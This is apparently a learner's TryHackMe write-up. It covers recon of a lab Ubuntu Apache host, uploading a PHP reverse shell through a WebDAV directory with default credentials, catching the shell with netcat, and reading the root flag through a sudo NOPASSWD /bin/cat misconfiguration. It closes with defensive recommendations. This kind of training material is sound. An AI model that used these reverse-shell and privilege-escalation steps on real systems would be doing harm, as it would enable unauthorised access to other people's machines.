\# TryHackMe Writeup – WebDAV Exploitation \& Linux Privilege Escalation



\## 1. Lab Information



| Item             | Details           |

| ---------------- | ----------------- |

| Platform         | TryHackMe         |

| Target IP        | `10.48.133.99`    |

| Attacker Machine | Kali Linux        |

| Target OS        | Ubuntu            |

| Web Server       | Apache 2.4.18     |

| Initial Access   | PHP Reverse Shell |

| Initial User     | `www-data`        |

| Final Objective  | Read root flag    |



\## 2. Reconnaissance



\### Nmap – Port Scanning



Command:

```

nmap -sC -sV 10.48.133.99

```



Purpose:



\- Identify open ports.

\- Detect running services.

\- Identify service versions.

\- Run default Nmap scripts.



\*\*Results:\*\*



| Port | State | Service | Version       |

| ---- | ----- | ------- | ------------- |

| 80   | Open  | HTTP    | Apache 2.4.18 |



Finding:







The target was running an Apache web server on port 80, displaying the default Ubuntu Apache page.



\## 3. Web Enumeration



\### Gobuster – Directory Enumeration



Command:

```

gobuster dir -u http://10.48.133.99 -w /usr/share/wordlists/dirb/common.txt

```



Purpose:







Discover hidden directories and files on the web server.







\*\*Results:\*\*



| Directory       | Status Code | Meaning                 |

| --------------- | ----------- | ----------------------- |

| `.htpasswd`     | 403         | Forbidden               |

| `.htaccess`     | 403         | Forbidden               |

| `index.html`    | 200         | Accessible              |

| `server-status` | 403         | Forbidden               |

| `webdav`        | 401         | Authentication required |



Important finding:







The `/webdav/` directory returned HTTP 401, indicating that authentication was required.







This suggested that WebDAV functionality was available on the server.



\## 4. WebDAV Enumeration



\### DAVtest



First, I tested the WebDAV service.







Incorrect command:

```

davtest -url http://10.48.133.99 /webdav/ -auth wampp:xampp

```



Correct command:

```

davtest -url http://10.48.133.99/webdav/ -auth wampp:xampp

```



Purpose:



\- Test WebDAV connectivity.

\- Check whether files can be uploaded.

\- Identify accepted file extensions.

\- Test whether uploaded files can be accessed or executed.



\*\*Important results:\*\*



| Test               | Result                    |

| ------------------ | ------------------------- |

| WebDAV connection  | SUCCESS                   |

| Create directory   | SUCCESS                   |

| Upload PHP file    | SUCCESS                   |

| PHP execution test | SUCCESS response reported |



Finding:







The WebDAV directory accepted file uploads, including PHP files. This indicated a potentially dangerous configuration because uploaded server-side scripts might be executable.







The execution result should be independently verified before concluding that PHP execution is confirmed.



\## 5. Password Hash Investigation



I also attempted to investigate a password hash using Hashcat.

I searched for hashcat example hashes and found the exact MD5 hashtaht git in password.dav file.







Command:

```

hashcat -m 1600 hash.txt /usr/share/wordlists/rockyou.txt

```



Purpose:



\- Perform dictionary-based password recovery.

\- Test candidate passwords against an Apache MD5-based password hash.



Hashcat identified the hash mode as:







`1600 – Apache $apr1$ MD5`







However, I stopped the process before it completed.







\*\*Result:\*\* No password was recovered in the captured output.



\## 6. Initial Access – PHP Reverse Shell



\### Step 1: Prepare the PHP reverse shell



Copied the Kali Linux PHP reverse shell template:

```

cp /usr/share/webshells/php/php-reverse-shell.php .

```



Edited the file:

```

nano php-reverse-shell.php

```



Configured the reverse shell with the attacker's IP address and listening port.







Attacker IP:







`192.168.132.237`







Listening port:







`1234`



\### Step 2: Connect to WebDAV



Command:

```

cadaver http://10.48.133.99/webdav/

```



Authenticated using the WebDAV credentials provided by the lab.



\### Step 3: Upload the PHP file



Inside the Cadaver interactive prompt:

```

put php-reverse-shell.php

```



The upload completed successfully.



\### Step 4: Start the Netcat listener



On Kali Linux:

```

nc -lvnp 1234

```



Purpose:



\- Listen for incoming connections.

\- Receive the reverse shell connection.



\### Step 5: Trigger the uploaded PHP file



Accessed the uploaded PHP file through the WebDAV web path while the Netcat listener was running.







A reverse shell connection was successfully established.







\*\*Initial access obtained!\*\*



\## 7. Initial Shell Enumeration



After obtaining the reverse shell, I checked the current user.







Command:

```

id

```



Output:

```

uid=33(www-data) gid=33(www-data) groups=33(www-data)

```



Checked the username:

```

whoami

```



Output:

```

www-data

```



Checked the current directory:

```

pwd

```



Output:

```

/

```



Finding:







The reverse shell provided access as `www-data`, which is the account commonly used by Apache web servers.



\## 8. User Flag Discovery



Navigated to the home directory:

```

cd /home

ls

```



Discovered:

```

merlin

wampp

```



Navigated to Merlin's home directory:

```

cd /home/merlin

ls

```



Found:

```

user.txt

```



Read the user flag:

```

cat user.txt

```



\*\*User flag:\*\* `\[REDACTED – insert flag locally if permitted]`



\## 9. Linux Privilege Escalation



\### Step 1: Check sudo permissions



Initially, I entered:

```



sudo -l

```



Output:

```

Matching Defaults entries for www-data on ubuntu:

&#x20;   env\_reset, mail\_badpass,

&#x20;   secure\_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin



User www-data may run the following commands on ubuntu:



&#x20;   (ALL) NOPASSWD: /bin/cat

```



\### Step 2: Understand the vulnerability



The output revealed:

```

(ALL) NOPASSWD: /bin/cat

```



This means:



\- The current user can execute `/bin/cat` as any user.

\- `NOPASSWD` means sudo does not require a password.

\- The permitted command can be executed with root privileges.



This is a sudo misconfiguration.



\### Step 3: Access the root flag



First, I attempted:

```

cat /root/root.txt

```



Result:

```

Permission denied

```



The current `www-data` account did not have permission to read the root flag directly.







I then used the permitted sudo command:

```

sudo cat /root/root.txt

```



Successfully retrieved the root flag.







\*\*Root flag:\*\* `\[REDACTED – insert flag locally if permitted]`



\## 10. Key Vulnerabilities Identified



| Vulnerability                                | Impact                                    |

| -------------------------------------------- | ----------------------------------------- |

| WebDAV writable directory                    | Allowed file uploads                      |

| Potentially executable PHP uploads           | Enabled a route to initial access         |

| Weak sudo configuration                      | Allowed root-level file reading           |

| Excessive privileges for web service account | Increased impact of web server compromise |



\## 11. Tools Used



| Tool       | Purpose                                     |

| ---------- | ------------------------------------------- |

| Nmap       | Network and service enumeration             |

| Gobuster   | Web directory enumeration                   |

| DAVtest    | WebDAV configuration testing                |

| Cadaver    | WebDAV interaction and file upload          |

| Hashcat    | Password hash investigation                 |

| Netcat     | Reverse shell listener                      |

| Nano       | Editing PHP reverse shell configuration     |

| Linux sudo | Privilege enumeration and command execution |



\## 12. Lessons Learned



During this room, I learned:



1\. How to identify open ports and services using Nmap.

2\. How to discover hidden web directories using Gobuster.

3\. How to identify and investigate WebDAV services.

4\. How to test file upload functionality.

5\. How reverse shells establish connections between an attacker and a target.

6\. How to enumerate Linux users and permissions.

7\. How to identify dangerous sudo configurations using `sudo -l`.

8\. How unrestricted sudo access to certain commands can expose sensitive root-owned files.



\## 13. Security Recommendations



To prevent similar vulnerabilities:



\- Disable WebDAV if it is not required.

\- Restrict WebDAV write permissions.

\- Prevent uploaded PHP files from executing.

\- Store uploaded files outside the web root.

\- Avoid using overly permissive sudo configurations.

\- Apply the principle of least privilege to web server accounts.

\- Regularly audit sudo permissions and web server configurations.



\## 14. Conclusion



This lab provided practical experience with web enumeration, WebDAV testing, file upload functionality, reverse shell access and Linux privilege enumeration.







I successfully obtained an initial shell as `www-data`, discovered the user flag and identified a sudo misconfiguration that allowed me to read the root flag.







The exercise helped improve my understanding of Linux privilege escalation and common web server security weaknesses.





